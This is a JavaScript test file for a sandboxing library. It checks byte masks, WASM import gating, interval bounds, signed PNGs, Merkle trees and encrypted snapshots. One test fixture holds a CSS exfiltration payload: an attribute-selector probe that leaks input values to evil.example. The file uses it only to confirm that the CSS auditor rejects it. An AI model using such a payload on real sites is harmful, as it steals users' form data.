import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  VERSION,
  ByteMaskBox,
  ASCII_PRINTABLE,
  HEX_BYTES,
  SAFE_TEXT_NO_STEGO,
  PURE_MATH_BOX,
  MEMORY_SANDBOX_BOX,
  FULL_BOX,
  assembleBoxed,
  verifyAsmBox,
  runBoxedAsm,
  compileExprToWasm,
  inspectWasmBinary,
  verifyWasmBox,
  injectForbiddenImportWasm,
  instantiateBoxedWasm,
  IntervalBox,
  IntervalViolationError,
  evaluateExpressionBox,
  encodeFramedBox,
  verifyFramedBox,
  auditCssBox,
  generateProceduralPatternRgba,
  parsePngChunks,
  createMediaBoundaryBox,
  verifyMediaBoundaryBox,
  deriveChildMediaBox,
  ECS_MERKLE_LEAF_KEYS,
  packCharsAndDwords,
  EcsRigidbodyArena,
  encodeBytesToDna2Bit,
  decodeDna2BitToBytes,
  analyzeDna,
  buildEcsMerkleTree,
  sealEcsMerkleBundle,
  verifyEcsMerkleBundle,
  MIN_PBKDF2_ITERATIONS,
  TRUTH_STATES,
  encryptBoxSnapshot,
  decryptBoxSnapshot,
  TruthLedger,
} from "../src/index.js";

const __dirname = path.dirname(fileURLToPath(import.meta.url));

test("Package parity: src/*.js and docs/lib/*.js are byte-identical", (t) => {
  assert.equal(VERSION, "3.0.0");
  const docsDir = path.join(__dirname, "../docs/lib");
  if (!fs.existsSync(docsDir)) { t.skip("docs/ not included in published npm tarball"); return; }
  const files = [
    "index.js",
    "byte-char-box.js",
    "opcode-asm-box.js",
    "wasm-box.js",
    "interval-ds-box.js",
    "css-box.js",
    "media-box.js",
    "ecs-merkle-box.js",
    "encrypted-box.js",
    "ed25519-trust.js",
  ];
  for (const f of files) {
    const a = fs.readFileSync(path.join(__dirname, "../src", f), "utf8");
    const b = fs.readFileSync(path.join(docsDir, f), "utf8");
    assert.equal(a, b, `Mismatch between src/${f} and docs/lib/${f}`);
  }
});

test("H1: 256-bit ByteMaskBox algebra & SAFE_TEXT_NO_STEGO block carriers at O(1)", () => {
  assert.equal(HEX_BYTES.isSubsetOf(ASCII_PRINTABLE), true);
  assert.equal(ASCII_PRINTABLE.isSubsetOf(HEX_BYTES), false);
  assert.equal(HEX_BYTES.auditBytes("DeadBeef09").ok, true);
  assert.equal(HEX_BYTES.auditBytes("XYZ!").ok, false);

  const nulAudit = ASCII_PRINTABLE.auditBytes(new Uint8Array([0x41, 0x00, 0x42]));
  assert.equal(nulAudit.ok, false);
  assert.equal(nulAudit.violations[0].hex, "0x00");

  const stegoSample = "Hello\u200B\uFE0F\u202EWorld";
  const strAudit = SAFE_TEXT_NO_STEGO.auditString(stegoSample);
  assert.equal(strAudit.ok, false);
  assert.equal(strAudit.violationCount, 3);
  assert.deepEqual(
    strAudit.violations.map((v) => v.category),
    ["ZERO_WIDTH_STEGO", "VARIATION_SELECTOR", "BIDI_OVERRIDE"],
  );
  assert.equal(SAFE_TEXT_NO_STEGO.auditString("Normal UTF-8 text: café 123\n").ok, true);

  const empty = new ByteMaskBox("Empty");
  assert.equal(empty.intersect(HEX_BYTES).allowedCount(), 0);
});

test("H2: Static ASM/Opcode verifier enforces capability mask, stack envelope & jumps before execution", () => {
  const mathProg = assembleBoxed(`
    PUSH 6
    STORE 0
    LOAD 0
    PUSH 7
    MUL
    HALT
  `);
  const okCheck = verifyAsmBox(mathProg, { allowedOpcodes: PURE_MATH_BOX });
  assert.equal(okCheck.ok, true);
  assert.deepEqual(okCheck.stackEnvelope, [0, 2]);
  const res = runBoxedAsm(mathProg, { allowedOpcodes: PURE_MATH_BOX });
  assert.equal(res.top, 42);

  // Memory write inside PURE_MATH_BOX must fail statically BEFORE execution
  const memProg = assembleBoxed(`
    PUSH 99
    PUSH 0
    M_STORE
    HALT
  `);
  const denyCheck = verifyAsmBox(memProg, { allowedOpcodes: PURE_MATH_BOX });
  assert.equal(denyCheck.ok, false);
  assert.equal(denyCheck.violations[0].code, "OPCODE_CAPABILITY_DENIED");
  assert.throws(() => runBoxedAsm(memProg, { allowedOpcodes: PURE_MATH_BOX }), /OPCODE_CAPABILITY_DENIED/);

  // Allowed inside MEMORY_SANDBOX_BOX / FULL_BOX
  assert.equal(verifyAsmBox(memProg, { allowedOpcodes: MEMORY_SANDBOX_BOX }).ok, true);
  assert.equal(verifyAsmBox(assembleBoxed("PUSH 5\nEMIT\nHALT"), { allowedOpcodes: FULL_BOX }).ok, true);

  // Stack underflow caught statically
  const underflowProg = assembleBoxed("ADD\nHALT");
  const uf = verifyAsmBox(underflowProg, { allowedOpcodes: PURE_MATH_BOX });
  assert.equal(uf.ok, false);
  assert.equal(uf.violations[0].code, "STATIC_STACK_UNDERFLOW");
});

test("H3: Pure-JS LEB128 WASM compiler + pre-instantiation verifier + native WebAssembly.instantiate()", async () => {
  const expr = "sqrt(x * x + y * y)";
  const wasmBytes = compileExprToWasm(expr, { memoryPages: 1 });
  const inspected = inspectWasmBinary(wasmBytes);
  assert.equal(inspected.imports.length, 0);
  assert.equal(inspected.memoryLimits[0].maxPages, 1);
  assert.equal(inspected.boundaryManifest.schema, "boundary-box/wasm/1");
  assert.equal(inspected.boundaryManifest.expr, expr);

  const { exports } = await instantiateBoxedWasm(wasmBytes, { maxImports: 0, maxMemoryPages: 1 });
  assert.equal(exports.eval(3, 4), 5);
  assert.equal(exports.eval(5, 12), 13);

  // Inject forbidden import and verify pre-instantiation gate rejects fail-closed
  const rogueWasm = injectForbiddenImportWasm("x + y");
  const bad = verifyWasmBox(rogueWasm, { maxImports: 0 });
  assert.equal(bad.ok, false);
  assert.equal(bad.violations[0].code, "FORBIDDEN_WASM_IMPORT");
  await assert.rejects(() => instantiateBoxedWasm(rogueWasm, { maxImports: 0 }), /FORBIDDEN_WASM_IMPORT/);
});

test("H4: Interval arithmetic soundly bounds grids, traps div-by-zero intervals & FramedBoxStruct catches tamper", async () => {
  const expr = "(x * y) + sqrt(x)";
  const bound = evaluateExpressionBox(expr, { x: [1, 9], y: [2, 5] });
  // Grid sweep verification: every concrete point must lie inside [bound.lo, bound.hi]
  for (let x = 1; x <= 9; x += 0.5) {
    for (let y = 2; y <= 5; y += 0.5) {
      const val = x * y + Math.sqrt(x);
      assert.ok(bound.contains(val), `Point (${x},${y})=${val} escaped [${bound.lo},${bound.hi}]`);
    }
  }

  // Divisor straddling 0 fails closed statically
  assert.throws(
    () => evaluateExpressionBox("x / y", { x: [1, 10], y: [-1, 1] }),
    (err) => err instanceof IntervalViolationError && err.code === "DIVISOR_CONTAINS_ZERO",
  );
  assert.equal(IntervalBox.point(5).clamp(0, 3).hi, 3);

  // FramedBoxStruct encode/verify + 1-byte tamper check
  const packet = await encodeFramedBox({ layer: "H4", min: 0, max: 100 });
  const okRes = await verifyFramedBox(packet, (f) => f.min <= f.max);
  assert.equal(okRes.ok, true);

  const tampered = new Uint8Array(packet);
  tampered[20] ^= 0x01;
  const badRes = await verifyFramedBox(tampered);
  assert.equal(badRes.ok, false);
});

test("H5: CSS containment auditor + Immutable PNG (bbOx + Ed25519) create, verify, derive child & reject 1-byte tamper", async () => {
  const safeCss = `.card { contain: layout style paint; z-index: 10; position: relative; color: #fff; }`;
  assert.equal(auditCssBox(safeCss).ok, true);

  const toxicCss = `@import url('https://evil.example/a.css'); input[value^="s"] { background: url(https://evil.example/leak?c=s); z-index: 99999; position: fixed; }`;
  const cssAudit = auditCssBox(toxicCss);
  assert.equal(cssAudit.ok, false);
  const codes = cssAudit.violations.map((v) => v.code);
  assert.ok(codes.includes("CSS_IMPORT_DENIED"));
  assert.ok(codes.includes("CSS_URL_EXFIL_DENIED"));
  assert.ok(codes.includes("CSS_ATTR_PROBE_DENIED"));
  assert.ok(codes.includes("CSS_ZINDEX_ESCAPE"));
  assert.ok(codes.includes("CSS_FIXED_POS_DENIED"));
  assert.ok(codes.includes("CSS_MISSING_CONTAINMENT"));

  // Mint immutable PNG with bbOx chunk + WebCrypto Ed25519 signature
  const rgba = generateProceduralPatternRgba(32, 32, 7);
  const parentBox = await createMediaBoundaryBox({
    width: 32,
    height: 32,
    rgba,
    metadata: { label: "genesis-frame", generation: 0 },
  });
  const verifiedParent = await verifyMediaBoundaryBox(parentBox.pngBytes, parentBox.publicKeyJwk);
  assert.equal(verifiedParent.trusted, true);
  assert.equal(verifiedParent.ok, true);
  assert.equal(verifiedParent.crcValid, true);
  assert.equal(verifiedParent.payloadHashMatch, true);
  assert.equal(verifiedParent.signatureValid, true);

  // Derive child PNG & verify lineage back to parentBoxDigest
  const childBox = await deriveChildMediaBox(parentBox.pngBytes, {
    width: 32,
    height: 32,
    rgba: generateProceduralPatternRgba(32, 32, 99),
    metadata: { label: "derived-frame" },
  });
  const verifiedChild = await verifyMediaBoundaryBox(childBox.pngBytes, { expectedPublicKeys: childBox.publicKeyJwk });
  assert.equal(verifiedChild.ok, true);
  assert.equal(verifiedChild.manifest.payload.parentBoxDigest, verifiedParent.boxDigest);

  // Flip 1 pixel byte inside IDAT chunk -> fails closed immediately
  const parsed = parsePngChunks(parentBox.pngBytes);
  const idatChunk = parsed.chunks.find((c) => c.type === "IDAT");
  const tamperedPng = new Uint8Array(parentBox.pngBytes);
  tamperedPng[idatChunk.offset + 25] ^= 0xff;
  const tamperedCheck = await verifyMediaBoundaryBox(tamperedPng, parentBox.publicKeyJwk);
  assert.equal(tamperedCheck.ok, false);
  assert.equal(tamperedCheck.crcValid, false);
});

test("H6: ECS-Rigidbody Char/DWORD packing, 300-tick wall containment, 2-bit DNA codec & 3-Layer Merkle Ed25519 verification", async () => {
  const sample = "Run(3,4)=>25!";
  const packed = packCharsAndDwords(sample);
  assert.equal(packed.byteLength, 13);
  assert.equal(packed.chars.length, 13);
  assert.equal(packed.dwords.length, 4); // ceil(13 / 4)

  for (const mode of ["chars", "dwords"]) {
    const arena = new EcsRigidbodyArena({ mode, text: sample, width: 320, height: 180 });
    for (let i = 0; i < 300; i++) arena.step(1 / 60);
    const stats = arena.stats();
    assert.equal(stats.outOfBoundsCount, 0, `${mode} mode escaped containment wall`);
    assert.ok(stats.wallBounces > 0);
  }

  // Lossless 2-bit DNA codec + Shannon entropy <= 2.0
  const dna = encodeBytesToDna2Bit(sample);
  assert.equal(dna.length, sample.length * 4);
  const decoded = new TextDecoder().decode(decodeDna2BitToBytes(dna));
  assert.equal(decoded, sample);
  const dnaStats = analyzeDna(dna);
  assert.ok(dnaStats.shannonEntropyBits > 0 && dnaStats.shannonEntropyBits <= 2.0);
  assert.ok(dnaStats.gcPercent >= 0 && dnaStats.gcPercent <= 100);

  // 3-Layer RFC 6962 Merkle Tree + Ed25519 signature
  const leaves = {
    day: "Mon",
    month: "12",
    year: "2026",
    terminal: ":> SHA OK",
    dna,
    code: sample,
    time: "12:48:00",
    media: "frame-hash-abc",
  };
  assert.equal(ECS_MERKLE_LEAF_KEYS.length, 8);
  const tree = await buildEcsMerkleTree(leaves);
  assert.equal(tree.layer1.length, 8);
  assert.equal(tree.layer2.length, 4);
  assert.equal(tree.layer2Upper.length, 2);

  const bundle = await sealEcsMerkleBundle(leaves);
  const valid = await verifyEcsMerkleBundle(bundle, undefined, { expectedPublicKeys: bundle.publicKeySpkiB64 });
  assert.equal(valid.ok, true);
  assert.equal(valid.signatureValid, true);
  assert.equal(valid.rootMatch, true);

  // Mutate 'dna' (index 4) and 'code' (index 5) -> both sit under L2[2] and L2Upper[1]
  const tampered = await verifyEcsMerkleBundle(bundle, { ...leaves, dna: dna + "AAAA", code: sample + " " });
  assert.equal(tampered.ok, false);
  assert.equal(tampered.rootBroken, true);
  assert.deepEqual(tampered.tamperedKeys, ["dna", "code"]);
  assert.deepEqual(tampered.brokenLayer1, [4, 5]);
  assert.deepEqual(tampered.brokenLayer2, [2]);
  assert.deepEqual(tampered.brokenLayer2Upper, [1]);
});

test("H7: AES-256-GCM State Capsules (PBKDF2 >= 210k + SHA-256) fail closed on tamper/wrong passphrase & 9-State TruthLedger", async () => {
  assert.equal(MIN_PBKDF2_ITERATIONS, 210000);
  assert.equal(TRUTH_STATES.length, 9);

  await assert.rejects(
    () => encryptBoxSnapshot({ ok: true }, "secret", { iterations: 10000 }),
    /WEAK_PBKDF2_ITERATIONS/,
  );

  const ledger = new TruthLedger();
  ledger.record("c1", "WASM imports == 0", "VERIFIED_BY_TEST", "test/wasm-box");
  ledger.transition("c1", "VERIFIED_BY_EXEC", "live WebAssembly.instantiate ok");
  assert.equal(ledger.get("c1").history.length, 2);
  assert.throws(() => ledger.record("c2", "bad", "MADE_UP_STATE"), /INVALID_TRUTH_STATE/);

  const payload = { tag: "ecs-snapshot", score: 42, ledger: ledger.toJSON() };
  const enc = await encryptBoxSnapshot(payload, "correct-horse-battery-staple");
  const dec = await decryptBoxSnapshot(enc.bytes, "correct-horse-battery-staple");
  assert.equal(dec.ok, true);
  assert.deepEqual(dec.payload.tag, "ecs-snapshot");
  assert.equal(TruthLedger.fromJSON(dec.payload.ledger).get("c1").state, "VERIFIED_BY_EXEC");

  // Wrong passphrase fails closed
  const wrongPass = await decryptBoxSnapshot(enc.base64, "wrong-passphrase");
  assert.equal(wrongPass.ok, false);
  assert.equal(wrongPass.code, "AES_GCM_AUTH_FAILED");

  // Flip 1 byte in ciphertext -> fails outer SHA-256 check
  const mutated = new Uint8Array(enc.bytes);
  mutated[45] ^= 0xff;
  const tamperedCap = await decryptBoxSnapshot(mutated, "correct-horse-battery-staple");
  assert.equal(tamperedCap.ok, false);
  assert.equal(tamperedCap.code, "CAPSULE_SHA256_MISMATCH");
});
